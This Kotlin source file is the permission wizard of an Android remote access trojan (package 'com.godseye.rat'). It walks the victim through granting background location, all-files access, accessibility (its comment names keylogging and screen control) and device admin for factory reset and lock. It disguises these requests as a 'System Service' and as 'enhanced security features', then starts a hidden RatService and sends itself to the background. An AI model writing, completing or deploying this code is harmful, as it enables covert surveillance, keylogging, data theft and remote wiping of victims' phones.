package com.godseye.rat

import android.Manifest
import android.app.Activity
import android.app.AlertDialog
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.Settings

/**
 * First-run permission wizard.
 *
 * Order: runtime permissions → background location (API 30+, separate request)
 * → all-files access (API 30+) → accessibility service (keylogger/screen
 * control — previously never prompted, leaving half the command set dead)
 * → device admin (optional) → start RatService.
 */
class PermActivity : Activity() {

    companion object {
        private const val REQ_PERMS   = 1337
        private const val REQ_BG_LOC  = 1340
        private const val REQ_STORAGE = 1338
        private const val REQ_ACC     = 1341
        private const val REQ_ADMIN   = 1339
    }

    private enum class Step { RUNTIME, BG_LOC, STORAGE, ACCESSIBILITY, ADMIN, DONE }
    private var step = Step.RUNTIME

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        step = Step.RUNTIME
        advance()
    }

    private fun advance() {
        when (step) {
            Step.RUNTIME -> {
                val missing = PermissionGate.missing(this)
                if (missing.isEmpty()) { step = Step.BG_LOC; advance() }
                else requestPermissions(missing, REQ_PERMS)
            }
            Step.BG_LOC -> {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q &&
                    checkSelfPermission(Manifest.permission.ACCESS_BACKGROUND_LOCATION)
                        != PackageManager.PERMISSION_GRANTED
                ) {
                    try {
                        requestPermissions(
                            arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION),
                            REQ_BG_LOC)
                        return
                    } catch (_: Throwable) { }
                }
                step = Step.STORAGE; advance()
            }
            Step.STORAGE -> {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R &&
                    !Environment.isExternalStorageManager()) {
                    try {
                        startActivityForResult(
                            Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                                Uri.parse("package:$packageName")), REQ_STORAGE)
                        return
                    } catch (_: Throwable) {
                        try {
                            startActivityForResult(
                                Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION),
                                REQ_STORAGE)
                            return
                        } catch (_: Throwable) { }
                    }
                }
                step = Step.ACCESSIBILITY; advance()
            }
            Step.ACCESSIBILITY -> {
                if (!PermissionGate.isAccessibilityEnabled(this)) {
                    showAccessibilityDialog()
                    return
                }
                step = Step.ADMIN; advance()
            }
            Step.ADMIN -> {
                // Device admin for factory reset + lock — optional, don't block if denied
                try {
                    val dpm  = getSystemService(DEVICE_POLICY_SERVICE) as DevicePolicyManager
                    val comp = ComponentName(this, RatAdminReceiver::class.java)
                    if (!dpm.isAdminActive(comp)) {
                        val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).apply {
                            putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, comp)
                            putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                                "Required for enhanced security features.")
                        }
                        startActivityForResult(intent, REQ_ADMIN)
                        return
                    }
                } catch (_: Throwable) {}
                step = Step.DONE; advance()
            }
            Step.DONE -> launch()
        }
    }

    private fun showAccessibilityDialog() {
        try {
            AlertDialog.Builder(this)
                .setTitle("Enable System Service")
                .setMessage("Please enable \"System Service\" in the accessibility list to continue.")
                .setPositiveButton("Open Settings") { _, _ ->
                    try {
                        startActivityForResult(
                            Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS), REQ_ACC)
                    } catch (_: Throwable) { step = Step.ADMIN; advance() }
                }
                .setNegativeButton("Skip") { _, _ ->
                    step = Step.ADMIN; advance()
                }
                .setCancelable(false)
                .show()
        } catch (_: Throwable) {
            // No dialog-capable theme — fall back to opening settings directly
            try {
                startActivityForResult(
                    Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS), REQ_ACC)
            } catch (_: Throwable) { step = Step.ADMIN; advance() }
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int, permissions: Array<out String>, grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        when (requestCode) {
            REQ_PERMS  -> { step = Step.BG_LOC; advance() }
            REQ_BG_LOC -> { step = Step.STORAGE; advance() }
        }
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        when (requestCode) {
            REQ_STORAGE -> { step = Step.ACCESSIBILITY; advance() }
            REQ_ACC     -> { step = Step.ACCESSIBILITY; advance() }
            REQ_ADMIN   -> { step = Step.DONE; advance() }
        }
    }

    override fun onResume() {
        super.onResume()
        // Covers returning from Settings screens without a result
        if (step == Step.ACCESSIBILITY && PermissionGate.isAccessibilityEnabled(this)) {
            step = Step.ADMIN; advance()
        }
    }

    private fun launch() {
        Config.load(this)
        val svc = Intent(this, RatService::class.java)
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                startForegroundService(svc)
            else startService(svc)
        } catch (_: Throwable) {
            try { startService(svc) } catch (_: Throwable) {}
        }
        moveTaskToBack(true)
        finish()
    }
}
